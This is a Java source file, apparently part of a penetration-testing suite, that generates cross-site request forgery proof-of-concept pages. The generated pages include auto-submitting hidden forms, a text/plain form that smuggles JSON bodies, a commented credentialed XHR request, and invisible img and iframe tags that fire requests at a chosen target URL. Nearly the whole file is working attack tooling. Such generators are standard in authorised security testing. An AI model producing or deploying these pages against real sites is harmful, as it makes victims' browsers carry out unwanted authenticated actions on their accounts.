package com.ironsuite.core.tools;

import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.*;

/**
 * CSRF Proof-of-Concept HTML generator.
 * Creates auto-submitting HTML forms for demonstrating CSRF vulnerabilities.
 */
public class CsrfPocGenerator {

    public enum Method { GET, POST }
    public enum ContentType { FORM_URLENCODED, MULTIPART, JSON }

    public record CsrfConfig(
            String targetUrl,
            Method method,
            ContentType contentType,
            Map<String, String> parameters,
            boolean autoSubmit,
            String customBody
    ) {}

    /**
     * Generate a CSRF proof-of-concept HTML page.
     */
    public static String generate(CsrfConfig config) {
        StringBuilder html = new StringBuilder();
        html.append("""
                <!DOCTYPE html>
                <html>
                <head>
                    <title>IronSuite CSRF PoC</title>
                    <style>
                        body { font-family: Arial, sans-serif; background: #1a1a2e; color: #e0e0e0; 
                               display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
                        .container { background: #16213e; padding: 40px; border-radius: 12px; text-align: center;
                                     box-shadow: 0 8px 32px rgba(0,0,0,0.3); max-width: 500px; }
                        h1 { color: #00d2ff; margin-bottom: 20px; font-size: 24px; }
                        p { color: #a0a0b0; margin-bottom: 20px; }
                        button { background: linear-gradient(135deg, #0f3460, #00d2ff); color: white; border: none;
                                 padding: 12px 30px; border-radius: 6px; font-size: 16px; cursor: pointer; }
                        button:hover { opacity: 0.9; }
                        code { background: #0f3460; padding: 2px 6px; border-radius: 3px; font-size: 12px; }
                    </style>
                </head>
                <body>
                <div class="container">
                    <h1>🛡️ CSRF Proof of Concept</h1>
                    <p>Target: <code>%s</code></p>
                    <p>Method: <code>%s</code></p>
                """.formatted(escHtml(config.targetUrl()), config.method()));

        if (config.contentType() == ContentType.JSON && config.customBody() != null) {
            html.append(generateJsonCsrf(config));
        } else {
            html.append(generateFormCsrf(config));
        }

        if (config.autoSubmit()) {
            html.append("""
                    <script>
                        document.getElementById('csrfForm').submit();
                    </script>
                    """);
        }

        html.append("</div></body></html>");
        return html.toString();
    }

    private static String generateFormCsrf(CsrfConfig config) {
        StringBuilder sb = new StringBuilder();
        String enctype = config.contentType() == ContentType.MULTIPART ?
                " enctype=\"multipart/form-data\"" : "";

        sb.append(String.format(
                "<form id=\"csrfForm\" method=\"%s\" action=\"%s\"%s>\n",
                config.method().name(), escHtml(config.targetUrl()), enctype));

        if (config.parameters() != null) {
            for (Map.Entry<String, String> param : config.parameters().entrySet()) {
                sb.append(String.format("    <input type=\"hidden\" name=\"%s\" value=\"%s\" />\n",
                        escHtml(param.getKey()), escHtml(param.getValue())));
            }
        }

        if (!config.autoSubmit()) {
            sb.append("    <button type=\"submit\">Submit Request</button>\n");
        }
        sb.append("</form>\n");
        return sb.toString();
    }

    private static String generateJsonCsrf(CsrfConfig config) {
        StringBuilder sb = new StringBuilder();
        sb.append("""
                <form id="csrfForm" method="POST" action="%s" enctype="text/plain">
                    <input type="hidden" name='%s' value='' />
                """.formatted(escHtml(config.targetUrl()), escHtml(config.customBody())));
        if (!config.autoSubmit()) {
            sb.append("    <button type=\"submit\">Submit Request</button>\n");
        }
        sb.append("</form>\n");

        // Also generate XHR-based PoC for JSON content type
        sb.append("""
                <script>
                // Alternative: XMLHttpRequest-based CSRF (requires CORS misconfiguration)
                /*
                var xhr = new XMLHttpRequest();
                xhr.open('POST', '%s', true);
                xhr.setRequestHeader('Content-Type', 'application/json');
                xhr.withCredentials = true;
                xhr.send('%s');
                */
                </script>
                """.formatted(config.targetUrl(),
                config.customBody().replace("'", "\\'")));
        return sb.toString();
    }

    /**
     * Generate a simple GET-based CSRF PoC using an img tag.
     */
    public static String generateImgTag(String targetUrl) {
        return "<img src=\"" + escHtml(targetUrl) + "\" style=\"display:none\" />";
    }

    /**
     * Generate an iframe-based CSRF PoC.
     */
    public static String generateIframe(String targetUrl) {
        return "<iframe src=\"" + escHtml(targetUrl) + "\" style=\"display:none\"></iframe>";
    }

    private static String escHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace("\"", "&quot;").replace("'", "&#39;");
    }
}
